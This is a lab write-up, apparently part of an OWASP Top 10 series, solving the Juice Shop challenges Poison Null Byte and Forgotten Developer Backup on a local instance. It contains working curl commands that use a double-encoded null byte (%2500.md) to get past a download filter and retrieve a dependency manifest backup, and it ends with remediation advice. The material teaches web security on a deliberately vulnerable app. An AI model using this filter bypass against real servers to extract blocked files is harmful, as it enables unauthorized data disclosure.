# A03 — Software Supply Chain Failures

> A forgotten `package.json.bak` leaks the exact backend dependencies — and we grab it by sneaking a null byte past the download filter.

| | |
|---|---|
| **OWASP Top 10:2025** | A03 — Software Supply Chain Failures *(best-fit mapping)* |
| **Juice Shop challenge(s)** | Forgotten Developer Backup (⭐⭐⭐⭐), Poison Null Byte (⭐⭐⭐⭐) |
| **Vulnerability class** | Null-byte filter bypass → disclosure of dependency manifest |
| **Tool used** | `curl` (+ `python3` to parse JSON) |
| **Target** | OWASP Juice Shop v20.5.0 @ `http://localhost:3000` |
| **Attacker box** | WSL Ubuntu 26.04 — see [SETUP.md](SETUP.md) |

## 1. Background
Supply-chain attacks start with knowing *exactly* what a target depends on — package names and pinned versions. A leaked dependency manifest hands an attacker the shopping list of known-vulnerable libraries to attack. Here the manifest backup exists in `/ftp` but a download filter blocks `.bak`; we defeat the filter with a **Poison Null Byte**.

## 2. Prerequisites
- Lab running ([SETUP.md](SETUP.md)).
- The `/ftp` directory discovered in [A02](A02-security-misconfiguration.md).

## 3. Reconnaissance — how you find it
1. The `/ftp` listing ([A02](A02-security-misconfiguration.md)) shows `package.json.bak` and `package-lock.json.bak` — developer backups left behind.
2. Trying to download one returns an error: only `.md`/`.pdf` are allowed. So there's a **server-side extension check** between us and the file.
3. The classic bypass for "filename must end in X" checks on this kind of stack is the **null byte**: `file.bak\0.md`. The extension check (string compare) sees `.md`; the lower-level file open stops at the `\0` and opens `file.bak`.

## 4. Exploitation — step by step

### Step 1 — Confirm the filter blocks the backup
```bash
curl -s http://localhost:3000/ftp/package.json.bak
```
Output:
```
Only .md and .pdf files are allowed!
```
The server refuses the `.bak` extension.

### Step 2 — Craft the Poison Null Byte
We need the request to contain a real null byte followed by `.md`. Double-encode it so it survives to the server:
- `%00` = null byte, but the framework decodes once in the router. Sending `%2500` means the server decodes `%25` → `%`, leaving `%00`, which the file layer then treats as the terminator.
- Final path: `package.json.bak%2500.md`

```bash
curl -s "http://localhost:3000/ftp/package.json.bak%2500.md" | head -5
```
Output (start):
```json
{
  "name": "juice-shop",
  "version": "6.2.0-SNAPSHOT",
  "description": "An intentionally insecure JavaScript Web Application",
```
The filter saw `.md`; the OS opened `package.json.bak`. **Bypass successful** — this is the **Poison Null Byte** challenge.

### Step 3 — Harvest the supply-chain intel
Parse the manifest for the actionable bits:
```bash
curl -s "http://localhost:3000/ftp/package.json.bak%2500.md" \
  | python3 -c 'import sys,json;d=json.load(sys.stdin);print("name   :",d["name"]);print("version:",d["version"]);print("deps   :",list(d["dependencies"].items())[:6])'
```
Output:
```
name   : juice-shop
version: 6.2.0-SNAPSHOT
deps   : [('body-parser', '~1.18'), ('colors', '~1.1'), ('config', '~1.28'), ('cookie-parser', '~1.4'), ('cors', '~2.8'), ('dottie', '~2.0')]
```
We now have pinned dependency versions — e.g. the infamous sabotaged `colors` package and other dated libraries — ready to cross-reference against CVE databases. Retrieving this backup solves **Forgotten Developer Backup**.

## 5. Proof it worked
```bash
curl -s http://localhost:3000/api/Challenges/ \
  | python3 -c 'import sys,json;print([c["name"] for c in json.load(sys.stdin)["data"] if c["solved"] and c["name"] in ("Forgotten Developer Backup","Poison Null Byte")])'
# -> ['Forgotten Developer Backup', 'Poison Null Byte']
```

## Screenshot
![A03 — leaked package.json.bak via poison null byte](../screenshots/a03-cli.png)

## 6. Root cause
Two mistakes compound: (1) a build artifact/backup was shipped into a web-served directory, and (2) the download guard is a naive string check on the **URL-supplied** filename that doesn't canonicalize or reject null bytes, so `…bak%2500.md` passes the check but opens the `.bak`.

## 7. Impact
Full disclosure of the backend dependency tree and versions — the reconnaissance foundation for a targeted supply-chain / known-CVE attack. The same null-byte trick can pull other blocked files (e.g. the `.kdbx` secrets vault).

## 8. Remediation
- Never deploy backups/manifests to a web-reachable path; exclude them in build/ignore rules.
- Canonicalize and validate filenames server-side; **reject null bytes** and path traversal; compare against an allowlist of real files, not the requested string.
- Maintain an SBOM and run SCA (e.g. `npm audit`, Dependabot) so your own dependency risks are known before an attacker's.

## References
- OWASP Top 10: A03 Software Supply Chain Failures
- CWE-158: Improper Neutralization of Null Byte; CWE-530: Exposure of Backup File
